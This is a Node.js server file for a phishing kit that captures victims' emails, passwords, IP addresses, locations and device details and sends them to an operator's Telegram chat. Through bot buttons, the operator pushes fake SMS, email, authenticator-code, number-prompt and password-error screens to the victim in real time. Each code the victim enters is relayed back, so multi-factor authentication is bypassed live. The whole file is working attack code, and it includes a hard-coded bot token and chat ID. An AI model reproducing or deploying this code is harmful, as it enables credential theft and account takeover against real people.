const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const TelegramBot = require('node-telegram-bot-api');
const axios = require('axios');
const path = require('path');

// CONFIGURATION
const TOKEN = '9298862581:AAFIzAJ90AibWVmwylbOKDItr52lJS6_h5Y';
const ADMIN_CHAT_ID = '5345845281';

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const bot = new TelegramBot(TOKEN, { polling: true });

const activeSessions = {};
const awaitingNumber = {};

// Helper to get IP info
async function getIpInfo(ip) {
    try {
        const checkIp = (ip === '::1' || ip === '127.0.0.1' || ip === '::ffff:127.0.0.1') ? '' : ip;
        const res = await axios.get(`http://ip-api.com/json/${checkIp}`);
        return res.data.status === 'success' ? `${res.data.city}, ${res.data.country}` : 'Unknown Location';
    } catch (e) { return 'Location Unavailable'; }
}

// Endpoint to handle Page 2 Submission (Triggers Telegram Buttons)
app.post('/api/login2', async (req, res) => {
    const { sessionId, email, password } = req.body;
    
    if (activeSessions[sessionId]) {
        activeSessions[sessionId].step = 'waiting';
        activeSessions[sessionId].password2 = password;
    }

    const message = `🔑 <b>Pass 2 Received</b> (ID: <code>${sessionId}</code>)\nPassword: <code>${password}</code>`;

    const keyboard = {
        inline_keyboard: [
            [{ text: "🔢 Yes Prompt (Number)", callback_data: `prompt_${sessionId}` }],
            [{ text: "📱 SMS Code", callback_data: `sms_${sessionId}` }, { text: "📧 Email Code", callback_data: `email_${sessionId}` }],
            [{ text: "🔐 Auth Code", callback_data: `auth_${sessionId}` }, { text: "❌ Password Error", callback_data: `error_${sessionId}` }],
            [{ text: "✅ Success (Redirect)", callback_data: `success_${sessionId}` }]
        ]
    };

    bot.sendMessage(ADMIN_CHAT_ID, message, { parse_mode: 'HTML', reply_markup: keyboard });
    res.json({ status: 'waiting' });
});

// Endpoint to handle Page 3 Code Submission
app.post('/api/relay-code', (req, res) => {
    const { sessionId, code, type } = req.body;
    const message = `📥 <b>Code Captured</b> (ID: <code>${sessionId}</code>)\nType: ${type}\nCode: <code>${code}</code>`;
    bot.sendMessage(ADMIN_CHAT_ID, message, { parse_mode: 'HTML' });
    res.json({ status: 'success' });
});

// WebSocket Connection
io.on('connection', (socket) => {
    // Generate Session ID
    const sessionId = Math.random().toString(36).substring(2, 15);
    socket.join(sessionId);
    
    // Send Session ID to the client
    socket.emit('session_created', { sessionId });

    // Handle Page 1 Submission
    socket.on('init_session', async (data) => {
        const clientIp = socket.handshake.headers['x-forwarded-for'] || socket.handshake.address;
        const userAgent = socket.handshake.headers['user-agent'];
        const location = await getIpInfo(clientIp);

        activeSessions[sessionId] = {
            ip: clientIp,
            email: data.email,
            password1: data.password
        };

        const message = `🚨 <b>New Session Initiated</b>\n\n🆔 ID: <code>${sessionId}</code>\n📧 Email: ${data.email}\n🔑 Pass 1: ${data.password}\n🌐 IP: ${clientIp}\n📍 Loc: ${location}\n💻 Device: ${userAgent}`;
        bot.sendMessage(ADMIN_CHAT_ID, message, { parse_mode: 'HTML' });
    });
});

// Telegram Bot Interactions
bot.on('callback_query', (query) => {
    const data = query.data.split('_');
    const action = data[0];
    const sessionId = data[1];

    if (!activeSessions[sessionId]) return;

    if (action === 'prompt') {
        awaitingNumber[ADMIN_CHAT_ID] = sessionId;
        bot.sendMessage(ADMIN_CHAT_ID, `Enter a number (1-100) to send to user <code>${sessionId}</code>:`, { parse_mode: 'HTML' });
        bot.answerCallbackQuery(query.id, { text: `Waiting for your number...` });
    }
    else if (action === 'sms' || action === 'email' || action === 'auth') {
        io.to(sessionId).emit('screen-update', { step: action, type: action.toUpperCase() });
        bot.answerCallbackQuery(query.id, { text: `Sent ${action.toUpperCase()} request to user` });
    }
    else if (action === 'error') {
        io.to(sessionId).emit('screen-update', { step: 'password_error' });
        bot.answerCallbackQuery(query.id, { text: `Sent Password Error to user` });
    }
    else if (action === 'success') {
        io.to(sessionId).emit('screen-update', { step: 'success' });
        bot.answerCallbackQuery(query.id, { text: `Sent Success screen to user` });
    }
});

// Listen for text messages (Catch the manually typed number)
bot.on('message', (msg) => {
    const chatId = msg.chat.id;
    const text = msg.text;

    if (awaitingNumber[chatId]) {
        const sessionId = awaitingNumber[chatId];
        const num = parseInt(text);

        if (!isNaN(num) && num >= 1 && num <= 100) {
            io.to(sessionId).emit('screen-update', { step: 'number_prompt', number: num });
            bot.sendMessage(chatId, `✅ Number ${num} sent to user <code>${sessionId}</code>`, { parse_mode: 'HTML' });
            delete awaitingNumber[chatId];
        } else {
            bot.sendMessage(chatId, `❌ Invalid. Please type a number between 1 and 100.`);
        }
    }
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});